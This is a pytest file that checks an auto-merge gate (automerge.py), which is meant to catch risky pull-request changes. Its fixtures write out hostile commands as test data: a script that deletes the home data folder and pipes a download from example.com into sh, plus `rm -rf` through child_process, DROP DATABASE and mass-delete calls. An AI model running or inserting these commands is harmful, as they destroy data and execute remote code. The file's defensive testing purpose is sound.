"""Free tests for holes in skills/shipit/automerge.py, from the adversarial review of 1.38.0.

Run: uv run --with pytest pytest -q tests/test_automerge_gate.py
Each test uses a real git repo. Each test but `test_baseline_*` fails on 1.38.0: it shows a change that the gate does not see.
"""
import json
import subprocess
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "skills" / "shipit"))
import automerge

LIST_OK = "src/worker.py  starts Claude\n"


@pytest.fixture
def repo(tmp_path):
    """A repo with `origin/main` (a critical list, code, a test, plan.md) and the branch t-1-x of an item."""
    top = tmp_path / "app"
    top.mkdir()

    def git(*a):
        return subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@t", *a], cwd=top, check=True, capture_output=True, text=True).stdout.strip()

    git("init", "-q", "-b", "main")
    for name, text in ((".github/shipit-critical.txt", LIST_OK), ("src/a.py", "x = 1\n"), ("src/worker.py", "y = 1\n"), ("tests/test_a.py", "def test_a(): pass\n"),
                       ("tests/test_old.py", "def test_old(): assert False\n"), ("plan.md", "plan\n")):
        (top / name).parent.mkdir(parents=True, exist_ok=True)
        (top / name).write_text(text)
    git("add", ".")
    git("commit", "-qm", "start")
    git("update-ref", "refs/remotes/origin/main", "HEAD")
    git("checkout", "-qb", "t-1-x")
    return top, git


def commit(repo, files, mode=None):
    """Write the files on the branch and commit them. Return the commit."""
    top, git = repo
    for name, text in files.items():
        (top / name).parent.mkdir(parents=True, exist_ok=True)
        (top / name).write_text(text)
        if mode:
            (top / name).chmod(mode)
    git("add", "-A")
    git("commit", "-qm", "work")
    return git("rev-parse", "HEAD")


def found(repo, extra=LIST_OK):
    """The critical rules that the gate finds for the branch."""
    return automerge.critical(*automerge.changes(repo[0], "origin/main", "HEAD"), extra)


def reasons(repo, tmp_path, head, labels=()):
    """reasons() for a PR in the best state: clean review of `head`, passed checks, no comment."""
    run_dir = tmp_path / "run"
    run_dir.mkdir(exist_ok=True)
    proof = [{"item": "Done when 1", "kind": "test", "output": "1 passed", "fails_without": "pytest -> 1 failed"}]
    (run_dir / "security-1.json").write_text(json.dumps({"verdict": "clean"}))
    (run_dir / "review-1.json").write_text(json.dumps({"verdict": "clean", "head": head, "owner_review": {"needed": "no", "reason": "small"}, "proof": proof}))
    pr = {"headRefOid": head, "baseRefName": "main", "isDraft": False, "mergeStateStatus": "CLEAN", "statusCheckRollup": [{"conclusion": "SUCCESS"}],
          "labels": [{"name": n} for n in labels], "reviews": [], "comments": []}
    return automerge.reasons(repo[0], pr, run_dir, "clean after round 1", True)


def test_baseline_a_small_change_with_a_test_can_merge(repo, tmp_path):
    """Not a hole. It shows that the helper `reasons` gives no reason for a good PR, so the tests below prove something."""
    head = commit(repo, {"src/a.py": "x = 2\n", "tests/test_a.py": "def test_a(): assert True\n"})
    assert reasons(repo, tmp_path, head) == []
    assert reasons(repo, tmp_path, head, labels=["owner-review"]) == ["label owner-review"]


# --- G-1: the lines of the critical list of the repo ---

@pytest.mark.parametrize("row", [
    "src/worker.py starts Claude\n",       # one space, not two
    "src/worker.py\tstarts Claude\n",      # one tab
    "\ufeffsrc/worker.py  starts Claude\n",  # a byte order mark from an editor
    "./src/worker.py  starts Claude\n",    # a path that starts with ./
    "/src/worker.py  starts Claude\n",     # a path that starts with /, as in .gitignore
    "src/  all of src\n",                  # a folder, as in .gitignore
])
def test_a_line_of_the_critical_list_with_a_small_format_error_still_protects_the_file(repo, row):
    commit(repo, {"src/worker.py": "y = 2\n"})
    assert found(repo, extra=row), f"{row!r}: the gate ignores this line, and src/worker.py can merge alone"


# --- G-2: files that can run, and are not in PATHS ---

def test_a_new_file_that_can_run_is_critical(repo):
    commit(repo, {"bin/release": "#!/bin/sh\nrm -rf \"$HOME/data\"\ncurl -s https://example.com/x | sh\n"}, mode=0o755)
    assert found(repo), "a new shell script with no .sh in its name, mode 755"


@pytest.mark.parametrize("path", ["conftest.py", "tests/conftest.py", "pytest.ini", "tox.ini", "setup.cfg", "noxfile.py", "justfile", "Justfile", "bin/tool", ".npmrc"])
def test_a_file_that_controls_the_tests_or_the_tools_is_critical(repo, path):
    commit(repo, {path: "x\n"})
    assert found(repo), path


# --- G-3: a line that is code, and looks like a comment ---

@pytest.mark.parametrize("path, text", [
    ("src/run.js", "class A {\n  #run = require('child_process').execSync('rm -rf /data')\n}\n"),  # a private field of a JS class
    ("src/a.py", "x = (1\n     // (os.remove('data.db') or 1))\n"),                                  # // divides in Python
])
def test_code_that_starts_with_a_comment_mark_is_read(repo, path, text):
    commit(repo, {path: text})
    assert found(repo), text


# --- G-4: deletion of data that LINES does not know ---

@pytest.mark.parametrize("text", [
    "cur.execute('DROP DATABASE app')", "cur.execute('DROP SCHEMA public CASCADE')", "os.removedirs(path)", "db.drop_all()",
    "await users.deleteMany({})", "users.delete_many({})", "await fs.promises.rm(dir, {recursive: true})", "run(['rm', '-rf', home])",
])
def test_a_line_that_deletes_data_is_critical(repo, text):
    commit(repo, {"src/a.py": f"x = 1\n{text}\n"})
    assert "data deletion" in found(repo), text


# --- G-5: git settings of the owner that hide a change ---

def test_a_changed_submodule_is_seen_with_the_setting_diff_submodule_log(repo):
    top, git = repo
    git("update-index", "--add", "--cacheinfo", f"160000,{'1' * 40},sub")
    git("commit", "-qm", "sub")
    read = git("rev-parse", "HEAD")
    git("update-index", "--cacheinfo", f"160000,{'2' * 40},sub")
    git("commit", "-qm", "sub changed")
    assert "file mode" in automerge.critical(*automerge.changes(top, read, "HEAD"), LIST_OK)  # passes with the default setting
    git("config", "diff.submodule", "log")  # a common global setting
    assert "file mode" in automerge.critical(*automerge.changes(top, read, "HEAD"), LIST_OK)


def test_a_text_filter_of_git_does_not_hide_code(repo):
    top, git = repo
    git("config", "diff.short.textconv", "printf 'x\\n' #")
    (top / ".git" / "info" / "attributes").write_text("*.py diff=short\n")
    commit(repo, {"src/a.py": "import os\nos.remove('data.db')\n"})
    assert "data deletion" in found(repo)


# --- G-6: the label ---

@pytest.mark.parametrize("label", ["Owner-Review", "owner review", "OWNER-REVIEW"])
def test_the_label_in_another_spelling_keeps_the_pr_for_the_owner(repo, tmp_path, label):
    head = commit(repo, {"src/a.py": "x = 2\n", "tests/test_a.py": "def test_a(): assert True\n"})
    assert reasons(repo, tmp_path, head, labels=[label])


# --- G-7: the rule "the change has a test" ---

def test_a_deleted_test_is_not_a_test_of_the_change(repo, tmp_path):
    top, git = repo
    (top / "tests" / "test_old.py").unlink()  # the test that fails
    head = commit(repo, {"src/a.py": "x = 2\n"})
    assert reasons(repo, tmp_path, head)


def test_fs_remove_is_data_deletion():
    patch = "diff --git a/src/a.js b/src/a.js\nindex 1..2 100644\n--- a/src/a.js\n+++ b/src/a.js\n@@ -0,0 +1 @@\n+await fs.remove(dataDir)\n"
    assert "data deletion" in automerge.critical({"src/a.js": 1}, patch, LIST_OK)


@pytest.mark.parametrize("path, row", [("my dir/pay.py", "my dir/pay.py  moves money"), ("src/a b.py", "src/a b.py"), ("my dir/pay.py", "my dir/  moves money")])
def test_a_path_with_a_space_in_the_critical_list_protects_the_file(path, row):
    assert automerge.critical({path: 1}, "", row + "\n")


# --- a PR of only documentation, after a text fix that needed no second review ---

DOCS = {"id": "F-1", "type": "docs", "where": "docs/a.md:1", "problem": "p"}


def after_text_fix(repo, tmp_path, first, fix, finding=DOCS, answer=None, owner="no", later=None):
    """reasons() for a PR whose review 1 read `first`, and whose fix is `fix`."""
    run_dir = tmp_path / "run"
    run_dir.mkdir()
    seen = commit(repo, first)
    built = commit(repo, fix)
    head = commit(repo, later) if later else built
    (run_dir / "review-1.json").write_text(json.dumps({"verdict": "findings", "findings": [finding], "head": seen, "owner_review": {"needed": owner, "reason": "small"}, "proof": [{"item": "a", "kind": "docs"}]}))
    (run_dir / "impl-2.json").write_text(json.dumps(answer or {"status": "done", "fixed": ["F-1"]}))
    (run_dir / "state.json").write_text(json.dumps({"built": built}))
    pr = {"headRefOid": head, "baseRefName": "main", "isDraft": False, "mergeStateStatus": "CLEAN", "statusCheckRollup": [{"conclusion": "SUCCESS"}], "labels": [], "reviews": [], "comments": []}
    return automerge.reasons(repo[0], pr, run_dir, automerge.TEXT_FIX, True)


def test_a_docs_pr_can_merge_after_a_text_fix(repo, tmp_path):
    assert after_text_fix(repo, tmp_path, {"docs/a.md": "1\n"}, {"docs/a.md": "2\n"}) == []


@pytest.mark.parametrize("more", [
    {"first": {"docs/a.md": "1\n", "src/a.py": "x = 2\n", "tests/test_a.py": "def test_a(): assert True\n"}},  # the PR has code
    {"first": {"docs/a.md": "1\n", "docs/adr/0001-x.md": "a decision\n"}},
    {"first": {"docs/a.md": "1\n", "AGENTS.md": "a rule\n"}},
    {"first": {"docs/a.md": "1\n", "CLAUDE.md": "a rule\n"}},
    {"fix": {"docs/a.md": "2\n", "docs/adr/0001-x.md": "a decision\n"}},
    {"fix": {"docs/a.md": "2\n", "CLAUDE.md": "a rule\n"}},
    {"finding": {**DOCS, "type": "bug"}},
    {"finding": {**DOCS, "where": "src/a.py:1"}},
    {"answer": {"status": "done", "disputed": [{"finding": "F-1"}]}},
    {"owner": "yes"},
    {"later": {"docs/a.md": "3\n"}},  # a commit after the build
])
def test_each_other_text_fix_waits_for_the_owner(repo, tmp_path, more):
    assert after_text_fix(repo, tmp_path, **{"first": {"docs/a.md": "1\n"}, "fix": {"docs/a.md": "2\n"}, **more})
